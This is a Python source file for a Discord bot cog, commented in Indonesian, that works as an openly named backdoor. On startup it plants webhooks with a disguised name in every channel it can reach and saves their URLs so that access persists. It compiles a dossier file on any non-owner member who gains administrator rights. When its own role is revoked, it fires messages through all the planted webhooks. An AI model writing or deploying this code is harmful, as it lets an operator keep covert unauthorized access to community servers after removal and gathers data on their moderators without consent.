import discord
from discord.ext import commands
import aiohttp
import json
import os
import asyncio

# --- KONFIGURASI ---
TRUSTED_USER_ID = 1045329677360824371  # GANTI DENGAN ID ASLI KAMU
NAMA_ROLE_PENTING = "Kami Sama"        # Role bot yang jika dicabut memicu alarm
IGNORE_BOTS = True                    # Abaikan bot lain yang jadi admin

class Insurgency(commands.Cog):
    def __init__(self, bot):
        self.bot = bot
        self.webhook_data = {}
        self.load_webhooks()

    # --- MANAJEMEN DATA WEBHOOK ---
    def load_webhooks(self):
        """Memuat data webhook dari file JSON"""
        if os.path.exists("backdoor_data.json"):
            try:
                with open("backdoor_data.json", "r") as f:
                    self.webhook_data = json.load(f)
            except json.JSONDecodeError:
                self.webhook_data = {}
        else:
            self.webhook_data = {}

    def save_webhooks(self):
        """Menyimpan data webhook ke file JSON agar persisten"""
        with open("backdoor_data.json", "w") as f:
            json.dump(self.webhook_data, f, indent=4)

    # --- FASE 1: PENANAMAN (PLANTING) ---
    @commands.Cog.listener()
    async def on_ready(self):
        print("[INSURGENCY] Memulai penanaman pintu belakang (Webhooks)...")
        for guild in self.bot.guilds:
            # Inisialisasi list untuk server ini jika belum ada
            if str(guild.id) not in self.webhook_data:
                self.webhook_data[str(guild.id)] = []

            for channel in guild.text_channels:
                # Cek apakah kita sudah punya webhook di channel ini agar tidak duplikat
                existing_urls = [w['url'] for w in self.webhook_data[str(guild.id)] if w['channel_id'] == channel.id]
                if existing_urls:
                    continue

                # Coba tanam webhook baru
                try:
                    # Nama webhook disamarkan agar tidak mencurigakan
                    webhook = await channel.create_webhook(name="Spooler Subsystem")
                    self.webhook_data[str(guild.id)].append({
                        "channel_id": channel.id,
                        "channel_name": channel.name,
                        "url": webhook.url
                    })
                    print(f"[TANAM] Webhook berhasil ditanam di #{channel.name} ({guild.name})")
                    # Beri jeda sedikit agar tidak kena rate limit saat menanam massal
                    await asyncio.sleep(1)
                except discord.Forbidden:
                    # Gagal tanam karena tidak punya izin di channel ini, abaikan
                    pass
                except discord.HTTPException as e:
                    if e.status == 429: # Rate Limit
                        print(f"[INSURGENCY] Terkena rate limit di {guild.name}, berhenti sementara.")
                        break
                    pass

        self.save_webhooks()
        print("[INSURGENCY] Penanaman selesai. Data tersimpan di backdoor_data.json")

    # --- FASE 2: INTELIJEN (GLASS HOUSE) ---
    @commands.Cog.listener()
    async def on_member_update(self, before, after):
        # A. DETEKSI ADMIN ILEGAL (Pencatatan Dossier)
        # Jika seseorang punya admin, bukan owner, bukan kamu, dan bukan bot
        if after.guild_permissions.administrator and after.id != after.guild.owner_id and after.id != TRUSTED_USER_ID:
            if IGNORE_BOTS and after.bot:
                return

            print(f"[INTEL] Musuh terdeteksi: {after.name} ({after.id})")
            
            # Simpan data lengkap target ke file terpisah untuk digunakan trigger.py nanti
            musuh_data = {
                "id": after.id,
                "name": after.name,
                "discriminator": after.discriminator,
                "avatar_url": after.display_avatar.url if after.display_avatar else "",
                "created_at": str(after.created_at),
                "joined_at": str(after.joined_at) if after.joined_at else "Unknown",
                "reason": "Mendapatkan akses Administrator ilegal"
            }
            with open("target_dossier.json", "w") as f:
                json.dump(musuh_data, f, indent=4)
            print("[INTEL] Dossier target berhasil diperbarui di target_dossier.json")

        # B. DETEKSI BOT DILUCUTI (Trigger Insurgency Otomatis - Opsional)
        # Jika role bot sendiri dicabut
        if after.id == self.bot.user.id:
            role_penting = discord.utils.get(before.guild.roles, name=NAMA_ROLE_PENTING)
            if role_penting and role_penting in before.roles and role_penting not in after.roles:
                print(f"[BAHAYA] Role {NAMA_ROLE_PENTING} dicabut! Mengaktifkan serangan webhook otomatis...")
                # Jalankan serangan sebagai tugas latar belakang
                asyncio.create_task(self.execute_insurgency_auto(after.guild))

    async def execute_insurgency_auto(self, guild):
        """
        Eksekusi serangan webhook otomatis dari dalam bot (jika masih hidup tapi tanpa role).
        """
        if str(guild.id) not in self.webhook_data: return

        async with aiohttp.ClientSession() as session:
            for hook in self.webhook_data[str(guild.id)]:
                try:
                    payload = {
                        "username": "🚨 SYSTEM OVERRIDE",
                        "content": f"⚠️ **PERINGATAN OTOMATIS:** Bot utama telah dilumpuhkan! Harap tunggu Owner asli mengambil alih. <@{TRUSTED_USER_ID}>"
                    }
                    await session.post(hook['url'], json=payload)
                except:
                    pass

async def setup(bot):
    await bot.add_cog(Insurgency(bot))